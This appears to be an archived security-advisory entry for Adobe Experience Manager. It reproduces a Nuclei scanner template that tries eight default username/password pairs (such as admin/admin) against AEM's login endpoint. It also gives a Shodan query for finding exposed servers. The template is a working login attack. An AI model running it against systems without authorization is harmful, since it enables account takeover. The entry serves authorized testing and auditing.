---
title: 'aem-default-login: Adobe AEM Default Login'
cve: ''
severity: 高危
type: ''
vendor: adobe
product: Adobe AEM
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/aem/aem-default-login.yaml
biupoc_url: https://poc.biu.life/ti/jFQYnhdNH4vaIEgC4d7A-dRY-jCf-5S389uR3kUpxIdplFaSBd3SGeQLKM5LmJOV_ci51pfjf-rO_Qc
references:
- https://gist.github.com/mrtouch93/317370241c36a5de511576a51d5b41d3
- https://experienceleague.adobe.com/en/docs/experience-manager-65/content/security/security-configure-admin-password
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/aem/aem-felix-console.yaml
- https://experienceleaguecommunities.adobe.com/adobe-experience-manager-assets-9/changing-default-login-page-to-a-custom-login-page-76523
- https://medium.com/@SecTech/adobe-experience-manager-exploitation-24bd9eb75ed9
- https://trickest.com/blog/adobe-experience-manager-vulnerabilities-at-scale/
- https://github.com/SumedhDawadi/Custom-Nuclei-Template/blob/master/adobe-aem-default-credentials-5.yaml
- https://experienceleague.adobe.com/en/docs/experience-manager-cloud-manager/content/getting-started/first-time-login
- https://sourcedcode.com/blog/aem/how-to-login-to-aemaacs-local-publish-crx-de-system-console
---

# aem-default-login: Adobe AEM Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/jFQYnhdNH4vaIEgC4d7A-dRY-jCf-5S389uR3kUpxIdplFaSBd3SGeQLKM5LmJOV_ci51pfjf-rO_Qc) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Adobe AEM
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Adobe AEM default login credentials were discovered.shodan: http.component:"Adobe Experience Manager"

## PoC

```yaml
id: aem-default-login

info:
  name: Adobe AEM Default Login
  author: random-robbie
  severity: high
  description: Adobe AEM default login credentials were discovered.
  reference:
    - https://experienceleague.adobe.com/docs/experience-manager-64/administering/security/security-checklist.html?lang=en
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
    cpe: cpe:2.3:a:adobe:experience_manager:*:*:*:*:*:*:*:*
  metadata:
    max-request: 8
    shodan-query: http.component:"Adobe Experience Manager"
    product: experience_manager
    vendor: adobe
  tags: aem,default-login,adobe,vuln

http:
  - raw:
      - |
        POST /libs/granite/core/content/login.html/j_security_check HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded; charset=UTF-8
        Origin: {{BaseURL}}
        Referer: {{BaseURL}}/libs/granite/core/content/login.html

        _charset_=utf-8&j_username={{aem_user}}&j_password={{aem_pass}}&j_validate=true

    attack: pitchfork
    payloads:
      aem_user:
        - admin
        - grios
        - replication-receiver
        - vgnadmin
        - author
        - anonymous
        - jdoe@geometrixx.info
        - aparker@geometrixx.info
      aem_pass:
        - admin
        - password
        - replication-receiver
        - vgnadmin
        - author
        - anonymous
        - jdoe
        - aparker
    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200

      - type: word
        part: header
        words:
          - login-token
          - crx.default
        condition: and
# digest: 490a0046304402200f3a8dfa89bfb8a3bfbf1ba04eb3c710a8518b9b2df216da2a1ad5e001bd41b5022063e13bb2ef58e74a502282614c3f2fd965fe3a3df571bc93239f71aab498bc50:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_aem-default-login-adobe-aem-default-login.yaml`](../../pocs/2025/2025_aem-default-login-adobe-aem-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/aem/aem-default-login.yaml
- https://gist.github.com/mrtouch93/317370241c36a5de511576a51d5b41d3
- https://experienceleague.adobe.com/en/docs/experience-manager-65/content/security/security-configure-admin-password
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/aem/aem-felix-console.yaml
- https://experienceleaguecommunities.adobe.com/adobe-experience-manager-assets-9/changing-default-login-page-to-a-custom-login-page-76523
- https://medium.com/@SecTech/adobe-experience-manager-exploitation-24bd9eb75ed9
- https://trickest.com/blog/adobe-experience-manager-vulnerabilities-at-scale/
- https://github.com/SumedhDawadi/Custom-Nuclei-Template/blob/master/adobe-aem-default-credentials-5.yaml
- https://experienceleague.adobe.com/en/docs/experience-manager-cloud-manager/content/getting-started/first-time-login
- https://sourcedcode.com/blog/aem/how-to-login-to-aemaacs-local-publish-crx-de-system-console
